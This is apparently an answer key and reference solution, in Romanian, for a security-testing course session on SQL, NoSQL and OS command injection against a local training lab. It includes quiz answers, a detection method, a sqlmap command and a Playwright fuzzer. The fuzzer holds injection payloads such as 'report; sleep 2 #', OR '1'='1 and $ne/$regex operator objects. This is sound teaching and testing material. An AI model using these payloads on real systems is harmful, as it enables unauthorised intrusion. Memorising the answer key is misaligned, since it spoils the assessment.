**Răspuns corect:** Linia 3: `` const cmd = `convert --format ${format} --out /exports/${filename}.${format}`; ``

**Explicație:** Linia 3: `filename` intră nevalidat într-un șir interpretat de shell, așa că `filename` = `report; id` sau `report && whoami` adaugă comenzi (CWE-78, WSTG-INPV-12). În lab, shell-ul simulat răspunde cu ieșiri false, de exemplu `uid=1000(finpulse) gid=1000(finpulse) groups=1000(finpulse)`. Linia 5 agravează problema, pentru că întoarce clientului comanda și ieșirea ei. Linia 2 e corectă: `format` e restrâns la un allowlist. Linia 4 doar execută ce a construit linia 3 (problema e construcția). Fix din FinPulse SECURE: nu se folosește deloc shell. Exportul se face în cod, iar `filename` trece prin `^[A-Za-z0-9_-]{1,40}$` (altfel `400` „Invalid filename”) (dacă e nevoie de un program extern: `execFile` cu argumente separate, nu un șir).

#### Provocarea 9.5 – Metoda de detecție QualiAdept, în ordine (`sec-s5-9`)

**Răspuns corect:**

1. Baseline: cererea legitimă (`status=completed`), cu statusul, numărul de rezultate și ordinea salvate
2. Proba de sintaxă: un caracter special pentru contextul respectiv (`'` pe `status`, `abc` pe `limit`)
3. Contrastul: două variante care ar da același rezultat dacă inputul ar fi date (`''` față de `'`, `AND '1'='1` față de `AND '1'='2`)
4. Dovada minimă de impact: un rând pe care o interogare corectă nu l-ar putea întoarce (o tranzacție `t-beta`), după care te OPREȘTI
5. Raportul: cererea exactă, răspunsul, impactul, vectorul CVSS 4.0 și remedierea propusă
6. Retest pe versiunea reparată + testul automat de regresie în suită

**Explicație:** Ordinea din 2.4: baseline → sintaxă → contrast → dovadă minimă → raport → retest + regresie. Fiecare pas produce o dovadă salvată. Un raport care sare de la pasul 3 la „ar putea șterge baza de date” nu e luat în serios. Unul care arată pasul 5 (un rând `t-beta` primit cu token-ul lui Alice) nu poate fi contestat. „Te oprești” e parte din metodă: nu extragi date în plus, nu rulezi `--dump`. Retestul folosește EXACT aceeași secvență pe varianta reparată.

#### Provocarea 9.6 – Care cerere DOVEDEȘTE SQL Injection? (`sec-s5-4`)

**Răspuns corect:** Linia 4: `?status=x' OR '1'='1            → 200 OK · "total": 30, inclusiv 9021–9030 (t-beta)`

**Explicație:** Linia 4: condiția `OR '1'='1'` e mereu adevărată și, din cauza precedenței (`AND` înaintea lui `OR`), anulează și filtrul de tenant. Rezultatul: toate cele 30 de tranzacții din seed, inclusiv 9021–9030 ale lui Org Beta. Asta e dovada: impact de confidențialitate între tenanți (A03 + A01). Linia 2 (eroare la un singur apostrof) e un indiciu puternic, dar nu dovadă. Linia 3 (apostroful dublat dă 0 rânduri) confirmă că apostroful e interpretat de SQL. Liniile 1 și 5 sunt baseline. Toate sunt payload-uri de detecție, non-distructive: fără `DROP` sau `UPDATE`. În SECURE, `status` e validat ca enum (`completed`/`pending`/`failed`), deci orice altă valoare primește `400` „Invalid status”.

#### Provocarea 9.7 – Securizarea parametrilor dinamici de sortare (`?sort=amount`) (`sec-s5-3`)

**Răspuns corect:** D) Printr-un allowlist (mapare) pe server care respinge orice valoare necunoscută.

**Explicație:** D – corect: placeholder-ele leagă valori, nu identificatori, deci numele coloanei și direcția se aleg dintr-o mapare fixă pe server (`ALLOWED_SORTS[req.query.sort]`, `order` doar `ASC`/`DESC`), iar orice altă valoare primește `400` sau sortarea implicită. A – greșit: `trim()` nu elimină `, (SELECT …)` și nici alte expresii. B – greșit: cookie-ul e tot input controlat de client. C – greșit: dropdown-ul din UI se ocolește cu curl (graniță de încredere, S1).

#### Provocarea 9.8 – Care sunt remedieri reale pentru `/transactions`? (`sec-s5-5`)

**Răspuns corect:** A + B + C

**Explicație:** A – corect: parametrii legați nu pot schimba structura SQL. B – corect: identificatorii (coloana, direcția) nu pot fi parametrizați, deci se aleg dintr-un allowlist. C – corect: validarea de tip închide injecția în contextele numerice (`LIMIT 5 OFFSET 0; …`) și previne abuzul de resurse (`limit=1000000`). D – greșit: o blocklist de caractere se ocolește (contexte numerice fără apostrof, `ORDER BY`) și strică date legitime (`O'Brien`). E – greșit: un WAF bazat pe text se ocolește trivial (`OR 2>1`, comentarii, encoding). Poate exista ca apărare suplimentară, nu ca fix.

#### Provocarea 9.9 – Cum testezi NoSQL Injection pe un API MongoDB? (`sec-s5-2`)

**Răspuns corect:** B) `{"email": "admin@alpha.finpulse.test", "password": {"$ne": null}}` – obiect în loc de string.

**Explicație:** B – corect: dacă serverul nu verifică faptul că `password` e string, obiectul `{"$ne": null}` devine operator MongoDB („orice parolă diferită de null”) și login-ul trece fără parolă (CWE-943, WSTG-INPV-05.6). Același tip de problemă apare la Rocket.Chat, CVE-2021-22911. Fix: validare strictă de tip (`typeof password === 'string'` / zod), plus parole stocate ca hash și comparate cu `bcrypt.compare`, nu în query. A – test funcțional, nu injecție. C – sintaxă SQL, pe care MongoDB nu o interpretează. D – merită testat (câmp lipsă → `400`), dar nu e injecție de operator.

#### Provocarea 9.10 – Remedierea pentru operatorul `$regex` din căutare (`sec-s5-6`)

**Răspuns corect:** A) Validare de tip pe server: `email` doar string, iar orice obiect primește `400`.

**Explicație:** A – corect: dacă `email` poate fi doar string, un obiect `{"$regex": …}` (sau `$ne`, `$gt`) nu ajunge niciodată la query (CWE-943). În FinPulse SECURE aceeași cerere primește `400` „email must be a string”, iar filtrul de tenant e impus pe server. Ca alternativă, poți folosi un sanitizer de operatori aplicat recursiv. B – greșit: `$regex` e la al doilea nivel (`email.$regex`), deci un filtru doar pe primul nivel îl ratează. C – greșit: reduce cantitatea de date pe cerere, dar atacatorul paginează. D – greșit: încetinește atacul, dar operatorul injectat merge în continuare.

#### Provocarea 9.11 – sqlmap „cu mâna pe frână” (`sec-s5-15`)

**Răspuns corect:** C) `sqlmap -u "http://localhost:3000/api/v1/transactions?status=completed" -H "Authorization: Bearer $TOKEN" -p status --technique=B --level=1 --risk=1 --batch --flush-session`

**Explicație:** C – corect: `-p status` (doar parametrul suspect), `--technique=B` (boolean-blind, aceeași tehnică ca la testul manual), `--level=1 --risk=1` (cele mai puține payload-uri, fără `OR` pe instrucțiuni periculoase), `--flush-session` (retest real), doar pe lab-ul local. Rezultatul așteptat în modul vulnerabil e `parameter 'status' appears to be 'AND boolean-based blind' injectable`. A – greșit: `--dump-all` extrage date, iar dovada minimă e un singur rând. B – greșit: `--risk=3` poate modifica date (`OR` în `UPDATE`) și nu ai acord. D – greșit: `--os-shell` e exploatare, nu detecție, și e pe lista interzisă. E – greșit: producția nu e în regulile de angajare, iar un WAF nu repară codul. sqlmap confirmă, dar raportul rămâne cel manual.

#### Provocarea 9.12 – Id-ul WSTG pentru rândurile INJ-10…INJ-12 (`sec-s5-12`)

**Variante acceptate:** `WSTG-INPV-12`, `INPV-12`, `WSTG INPV 12`, `WSTG-INPV-012`

**Explicație:** WSTG-INPV-12 – Testing for Command Injection. Restul matricei: `WSTG-INPV-05` = SQL Injection (INJ-01…05), `WSTG-INPV-05.6` = NoSQL Injection (INJ-07, 08), `WSTG-ERRH-01` = mesajele de eroare (INJ-06, 13), `WSTG-ATHZ-02` = filtrul de tenant (INJ-03, 09). Clasificarea completă a constatării din export: `A03:2021 / A05:2025 Injection · CWE-78 · WSTG-INPV-12`. Rezultatul așteptat în modul secure: `400 Invalid filename`, în mai puțin de o secundă.

#### Provocarea 9.13 – Ce parametri NU se pot lega cu placeholder? (`sec-s5-10`)

**Răspuns corect:** C + D

**Explicație:** C și D – corecte: `sort` e un identificator, iar `order` e un cuvânt cheie. Placeholder-ele nu le pot lega, așa că valoarea din SQL trebuie să vină dintr-o mapare de pe server (`SORT_COLUMNS[req.query.sort]` → `createdAt`, `amount`…, iar direcția aleasă de server: `'ASC'`/`'DESC'`). Altfel răspunsul e `400 Invalid sort column` / `Invalid sort order`. A – greșit: `search` se leagă (`description LIKE ?` cu valoarea `%…%`, unde procentul face parte din valoare). B – greșit: `status = ?` plus enum-ul `completed|pending|failed`. E – greșit: în codul secure `LIMIT ? OFFSET ?` sunt legate ca numere, după validarea `limit must be an integer 1-100`. Concluzie: „am testat SQLi cu un apostrof în căutare” nu acoperă contextele fără ghilimele.

#### Provocarea 9.14 – Care sunt probe de NoSQL operator injection? (`sec-s5-14`)

**Răspuns corect:** B + C + E

**Explicație:** B – corect: operator de comparație. Dacă numărul de rezultate crește (vulnerabil: toți cei 8 clienți, din ambii tenanți), operatorul a fost interpretat. C – corect: contrastul boolean, unde două răspunsuri diferite înseamnă control asupra logicii. E – corect: operator la rădăcină. În modul vulnerabil întoarce tot, iar în secure primește `400`. A – greșit: e baseline-ul, o valoare legitimă (și un test de izolare: în secure, Alice primește zero rezultate pentru un client Beta, INJ-09). D – greșit: e un payload SQL într-un șir. Pentru un motor de documente e doar text, deci nu testează operatorii. În modul secure răspunsul la B, C și E e `400 {"error":"bad_request","message":"email must be a string"}`.

#### Provocarea 9.15 – Dovada time-based fără coincidențe (`sec-s5-13`)

**Răspuns corect:**

1. Baseline: exportul legitim (`"filename":"report"`) de 3 ori și notezi timpul (`curl -w '%{time_total}'`)
2. `"filename":"report; sleep 0 #"` de 3 ori – timpul trebuie să rămână cel din baseline
3. `"filename":"report; sleep 1 #"` și `"report; sleep 2 #"`, câte 3 repetări fiecare
4. Verifici relația liniară: întârzierea crește proporțional cu N (~0 s, ~1 s, ~2 s), deci nu e o coincidență de rețea
5. Controlul: același payload pe modul secure → `400 Invalid filename` în mai puțin de o secundă, apoi raportul cu tabelul de timpi

**Explicație:** Regula QualiAdept din 6.3: trei repetări, trei valori, o relație liniară, plus o cerere de control pe modul secure. Baseline-ul arată timpul normal, `sleep 0` arată că separatorul în sine nu încetinește nimic, `sleep 1`/`sleep 2` dau proporționalitatea. Folosește valori mici: în lab, `sleep` e limitat la 2 s, iar pe un sistem real nu vrei să ții thread-uri blocate. Canalul ales nu schimbă vulnerabilitatea, doar dovada. Out-of-band (DNS) se folosește doar cu acord explicit.

### Exercițiile de reflexie – indicații

**Capitolul 1 (intrări invizibile):** răspunsurile bune includ cel puțin un parametru de sortare (destinație `ORDER BY`), un header (de exemplu, `X-Forwarded-For` salvat în log sau într-o tabelă de audit, deci posibilă injecție de ordinul doi), un nume de fișier (destinație sistem de fișiere sau linie de comandă), o valoare salvată și recitită (injecție de ordinul doi) și un câmp JSON imbricat (filtru NoSQL). Metoda de confirmare preferată este întrebarea către dezvoltator sau code review-ul; mesajele de eroare sunt o confirmare indirectă.

**Capitolul Bonus (incidentele):** pentru TalkTalk, testul este matricea INJ-01…INJ-03 aplicată paginilor din inventarul complet de rute, rulată la fiecare release (inclusiv paginile moștenite); responsabilitatea de proces: inventarul de rute și dezafectarea paginilor vechi. Pentru MOVEit, testul unui produs terț este verificarea versiunii și a timpului de patch (Sesiunea 7), plus sondele INJ-01/INJ-02 pe un mediu izolat, cu acordul furnizorului. Pentru Rocket.Chat, testul este INJ-07 aplicat parametrului `token`: `{"$regex":"^a"}` trebuie să primească `400`, nu un răspuns diferit de cel pentru un token inexistent.

### Misiunea practică – soluție de referință pentru fuzzer

Soluția de referință a profesorului, verificată pe ambele moduri în GitHub Actions: toate cele 9 teste trec în `secure` (rularea `security-gates` https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083, 239/239 pe toată suita) și apar toate 9 ca eșecuri așteptate în `vulnerable` (rularea `vulnerable-demo` https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329363, 0 rezultate neașteptate):

```typescript
import { test, expect, USERS, knownVulnerability } from '../../lib/fixtures';

// QualiAdept · Security Testing (OWASP) · Sesiunea 5 – soluția de referință a misiunii practice
// Fuzzing de DETECȚIE, table-driven, pe toți parametrii lui /transactions, pe /customers/search și pe /exports.
// Regulile (oracolul) descriu comportamentul SECURIZAT: niciun 5xx, niciun mesaj de bază de date, niciun rând de la alt tenant,
// niciun operator NoSQL acceptat, nicio întârziere controlată de input. ⚖️ Doar pe laboratorul FinPulse local.

const SQL_PROBES = ["'", "''", '"', "x' OR '1'='1", '1 AND 1=1', '(SELECT 1)', '-1', 'abc', '%', '\\'];
const PARAMS = ['search', 'status', 'sort', 'order', 'page', 'limit'] as const;
const DB_ERROR = /SQLITE|SQL syntax|ORA-\d+|PG::|psql|unrecognized token|no such column/i;

test.describe('S5 · misiune: fuzzing de detecție pentru injecții', () => {
  test.beforeEach(async ({ lab }) => lab.reset());

  for (const param of PARAMS) {
    test(`/transactions?${param}=… nu produce 5xx, erori SQL sau date cross-tenant`, async ({ lab, request, labMode }) => {
      knownVulnerability(labMode, `A03 SQL injection via ${param}`);
      const headers = await lab.as(USERS.alice);
      for (const probe of SQL_PROBES) {
        const r = await request.get('/api/v1/transactions', { headers, params: { [param]: probe } });
        const text = await r.text();
        expect(r.status(), `${param}=${probe}`).toBeLessThan(500);
        expect(text, `${param}=${probe}`).not.toMatch(DB_ERROR);
        if (r.status() === 200) {
          for (const t of JSON.parse(text).items) expect(t.tenantId, `${param}=${probe}`).toBe('t-alpha');
        }
      }
    });
  }

  test('/customers/search respinge orice valoare care nu este string (operatori, liste, numere, câmpuri străine)', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'A03 NoSQL operator injection');
    const headers = await lab.as(USERS.alice);
    const bodies: unknown[] = [
      { email: { $ne: null } }, { email: { $gt: '' } }, { email: { $regex: '.*' } }, { email: { $in: ['billing@fabrikam.example'] } },
      { email: ['billing@contoso.example'] }, { email: 123 }, { tier: 'gold' }, { $or: [{}] },
    ];
    for (const data of bodies) {
      const r = await request.post('/api/v1/customers/search', { headers, data });
      expect(r.status(), JSON.stringify(data)).toBe(400);
      expect(await r.json()).toEqual({ error: 'bad_request', message: 'email must be a string' });
    }
  });

  test('/exports: o întârziere injectată (sleep) nu are efect și numele de fișier este validat', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'A03 OS command injection (time-based detection)');
    const headers = await lab.as(USERS.alice);
    const t0 = Date.now();
    const r = await request.post('/api/v1/exports', { headers, data: { format: 'csv', filename: 'report; sleep 2 #' } });
    const ms = Date.now() - t0;
    expect(r.status()).toBe(400);
    expect(ms, 'răspunsul nu trebuie să aștepte comanda injectată').toBeLessThan(1500);
  });

  test('/exports: formatul este validat (argument injection prin --format)', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'A03 argument injection in format');
    const headers = await lab.as(USERS.alice);
    const r = await request.post('/api/v1/exports', { headers, data: { format: 'csv --out /exports/../x', filename: 'report' } });
    expect(r.status()).toBe(400);
    expect(await r.json()).toEqual({ error: 'bad_request', message: 'Invalid format' });
  });
});
```

Puncte de discutat la corectare:

- **Parametrul `page`:** în modul vulnerabil, o valoare neîntreagă ajunge în `OFFSET` (vezi 3.5). Un fuzzer care testează doar `search` și `status` ratează această cale; de aceea lista de parametri este completă.
- **Oracolul de tenant** se aplică doar răspunsurilor `200`: un `400` nu are `items`.
- **Testul de timp** folosește un prag larg (1,5 s pentru un `sleep 2`), ca să nu fie instabil în CI; o variantă mai robustă compară cu media a trei cereri de baseline.
- **Argument injection pe `format`:** în modul securizat, allowlist-ul respinge orice valoare din afara listei; testul dovedește că remedierea nu a acoperit doar `filename`.

### Scripturile sesiunii

| Script (`examples/s5/`) | Ce demonstrează | Capitol |
|---|---|---|
| `s5_01_baseline.sh` | baseline-ul rutei de tranzacții (filtru, sortare, paginare) | 3.1 |
| `s5_02_sqli_errors.sh` | apostroful, apostroful dublat, eroarea și interogarea în răspuns | 3.2 |
| `s5_03_sqli_boolean.sh` | contrastul boolean și `OR '1'='1` între tenanți | 3.3 |
| `s5_04_sqli_orderby_limit.sh` | `ORDER BY` cu `CASE WHEN`, `LIMIT` și `OFFSET` | 3.5 |
| `s5_05_nosql.sh` | operatorii `$ne`, `$regex`, câmpul străin, `$where` | 5.2–5.3 |
| `s5_06_cmdi.sh` | `;`, `$( )`, `\|`, `&&`, `sleep` pe shell-ul simulat | 6.2–6.4 |

Fiecare script se rulează cu `bash examples/s5/<script>.sh` pe modul vulnerabil și cu `BASE=http://localhost:3001 bash examples/s5/<script>.sh` pe modul securizat; scripturile resetează laboratorul la început, deci pot fi rulate în orice ordine.
:::
